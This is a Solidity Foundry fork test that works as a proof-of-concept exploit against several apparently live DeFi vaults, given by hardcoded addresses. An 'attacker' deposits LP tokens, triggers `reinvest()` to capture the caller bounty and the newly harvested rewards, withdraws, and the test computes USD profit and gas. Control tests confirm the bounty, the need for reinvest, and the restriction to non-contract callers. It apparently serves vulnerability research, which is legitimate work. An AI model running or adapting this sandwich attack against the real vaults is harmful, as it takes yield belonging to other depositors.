// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.23;

import "forge-std/Test.sol";

interface IERC20F {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}
interface IVaultF is IERC20F {
    function deposit(uint256) external returns (uint256);
    function withdraw(uint256) external returns (uint256);
    function reinvest() external;
    function totalBalance() external view returns (uint256);
    function exchangeRate() external view returns (uint256);
    function underlying() external view returns (address);
    function pendingReward() external view returns (uint256);
}
interface IGaugeF {
    function earned(address) external view returns (uint256);
}
interface IChefF {
    function pendingReward(uint256, address) external view returns (uint256);
}
contract ReinvestHelper {
    function callReinvest(address vault) external {
        IVaultF(vault).reinvest();
    }
}

contract FlockLiveTest is Test {
    address constant UP_WETH = 0x46a22e09662b952f952B4896281C6f1d28349c8D;
    address constant WETH_RVH = 0xE599C891839804292Ed2776cCB7a6335F91bc459;
    address constant UP_USDG = 0x3Ba2E57660eF84C8431b374D3684d2510F897AC0;
    address constant GIGA = 0x8f3EA5D1333971F38026E04747D985748385F645;
    address constant UP = 0x57C0E45cB534413D1C20A4240955d6bB250BB4F1;
    address constant GIGA_TOKEN = 0x5BaaeC1B70864f01dbdb747358FF59F2E2cCF7D5;
    address constant UP_GAUGE = 0x57101f7d45B6Acf5F9f01380110a54155a469E98;
    address constant RVH_GAUGE = 0xF0A1cD33e5245b4F894D9C2F5dA9C84baBDaB0dd;
    address constant USDG_GAUGE = 0xD36E2005469581C698b94140191FeB62a200FC76;
    address constant GIGA_CHEF = 0xCA4E6055811264C185c7b3851f775Aa0933CD8d9;
    address attacker = address(0xA11CE);

    uint256 constant X500_UPWETH = 21867315500040372224;
    uint256 constant X500_WETHRVH = 138055111676322201600;
    uint256 constant X500_UPUSDG = 1020219824;
    uint256 constant X500_GIGA = 5315758745232670;

    uint256 constant LP_PRICE_UPWETH = 22.8651751971602e18;
    uint256 constant LP_PRICE_WETHRVH = 3.6217420269977216e18;
    uint256 constant LP_PRICE_UPUSDG = 490090457395.82495e18; // raw-unit price * 1e18
    uint256 constant LP_PRICE_GIGA = 94059.94966351979e18;
    uint256 constant UP_PRICE = 0.08809140515480102e18;
    uint256 constant GIGA_PRICE = 0.001368e18;

    function _run(address vault, uint256 X, address reward, uint256 lpPrice, uint256 rewardPrice) internal returns (uint256 lpGain, uint256 bounty, uint256 profitUsd, uint256 gasUsed) {
        address lp = IVaultF(vault).underlying();
        deal(lp, attacker, X, false);
        vm.startPrank(attacker, attacker);
        IERC20F(lp).approve(vault, type(uint256).max);
        uint256 g0 = gasleft();
        uint256 shares = IVaultF(vault).deposit(X);
        IVaultF(vault).reinvest();
        bounty = IERC20F(reward).balanceOf(attacker);
        IVaultF(vault).withdraw(shares);
        gasUsed = g0 - gasleft();
        vm.stopPrank();
        uint256 lpFinal = IERC20F(lp).balanceOf(attacker);
        lpGain = lpFinal > X ? lpFinal - X : 0;
        profitUsd = (lpGain * lpPrice + bounty * rewardPrice) / 1e18;
    }

    function testLive500_UPWETH() public {
        uint256 pend = IGaugeF(UP_GAUGE).earned(UP_WETH);
        (uint256 lpGain, uint256 bounty, uint256 p, uint256 gasUsed) = _run(UP_WETH, X500_UPWETH, UP, LP_PRICE_UPWETH, UP_PRICE);
        emit log_named_uint("pendingUP", pend);
        emit log_named_uint("lpGain_raw", lpGain);
        emit log_named_uint("bounty_raw", bounty);
        emit log_named_uint("profit_usd_1e18", p);
        emit log_named_uint("gasUsed", gasUsed);
        require(p > 0, "no positive profit");
    }
    function testLive500_WETHRVH() public {
        uint256 pend = IGaugeF(RVH_GAUGE).earned(WETH_RVH);
        (uint256 lpGain, uint256 bounty, uint256 p, uint256 gasUsed) = _run(WETH_RVH, X500_WETHRVH, UP, LP_PRICE_WETHRVH, UP_PRICE);
        emit log_named_uint("pendingUP", pend);
        emit log_named_uint("lpGain_raw", lpGain);
        emit log_named_uint("bounty_raw", bounty);
        emit log_named_uint("profit_usd_1e18", p);
        emit log_named_uint("gasUsed", gasUsed);
    }
    function testLive500_UPUSDG() public {
        uint256 pend = IGaugeF(USDG_GAUGE).earned(UP_USDG);
        (uint256 lpGain, uint256 bounty, uint256 p, uint256 gasUsed) = _run(UP_USDG, X500_UPUSDG, UP, LP_PRICE_UPUSDG, UP_PRICE);
        emit log_named_uint("pendingUP", pend);
        emit log_named_uint("lpGain_raw", lpGain);
        emit log_named_uint("bounty_raw", bounty);
        emit log_named_uint("profit_usd_1e18", p);
        emit log_named_uint("gasUsed", gasUsed);
    }
    function testLive500_GIGA() public {
        uint256 pend = IVaultF(GIGA).pendingReward();
        (uint256 lpGain, uint256 bounty, uint256 p, uint256 gasUsed) = _run(GIGA, X500_GIGA, GIGA_TOKEN, LP_PRICE_GIGA, GIGA_PRICE);
        emit log_named_uint("pendingGIGA", pend);
        emit log_named_uint("lpGain_raw", lpGain);
        emit log_named_uint("bounty_raw", bounty);
        emit log_named_uint("profit_usd_1e18", p);
        emit log_named_uint("gasUsed", gasUsed);
    }
    function testLiveXB_UPWETH() public {
        uint256 B = IVaultF(UP_WETH).totalBalance();
        (uint256 lpGain, uint256 bounty, uint256 p, uint256 gasUsed) = _run(UP_WETH, B, UP, LP_PRICE_UPWETH, UP_PRICE);
        emit log_named_uint("B_raw", B);
        emit log_named_uint("lpGain_raw", lpGain);
        emit log_named_uint("bounty_raw", bounty);
        emit log_named_uint("profit_usd_1e18", p);
        emit log_named_uint("gasUsed", gasUsed);
    }
    function testLiveXB_GIGA() public {
        uint256 B = IVaultF(GIGA).totalBalance();
        (uint256 lpGain, uint256 bounty, uint256 p, uint256 gasUsed) = _run(GIGA, B, GIGA_TOKEN, LP_PRICE_GIGA, GIGA_PRICE);
        emit log_named_uint("B_raw", B);
        emit log_named_uint("lpGain_raw", lpGain);
        emit log_named_uint("bounty_raw", bounty);
        emit log_named_uint("profit_usd_1e18", p);
        emit log_named_uint("gasUsed", gasUsed);
    }
    function testNegNoDepositBountyOnly() public {
        uint256 r0 = IERC20F(UP).balanceOf(attacker);
        vm.prank(attacker, attacker);
        IVaultF(UP_WETH).reinvest();
        uint256 r1 = IERC20F(UP).balanceOf(attacker);
        emit log_named_uint("bountyOnly", r1 - r0);
        require(r1 > r0, "no bounty");
    }
    function testNegWithdrawWithoutReinvest() public {
        address lp = IVaultF(UP_WETH).underlying();
        deal(lp, attacker, X500_UPWETH, false);
        vm.startPrank(attacker, attacker);
        IERC20F(lp).approve(UP_WETH, type(uint256).max);
        uint256 shares = IVaultF(UP_WETH).deposit(X500_UPWETH);
        IVaultF(UP_WETH).withdraw(shares);
        vm.stopPrank();
        uint256 lpFinal = IERC20F(lp).balanceOf(attacker);
        emit log_named_uint("lpFinal", lpFinal);
        emit log_named_uint("X", X500_UPWETH);
        require(lpFinal <= X500_UPWETH, "unexpected gain without reinvest");
    }
    function testNegContractCallerReverts() public {
        ReinvestHelper h = new ReinvestHelper();
        vm.expectRevert();
        h.callReinvest(UP_WETH);
    }
}
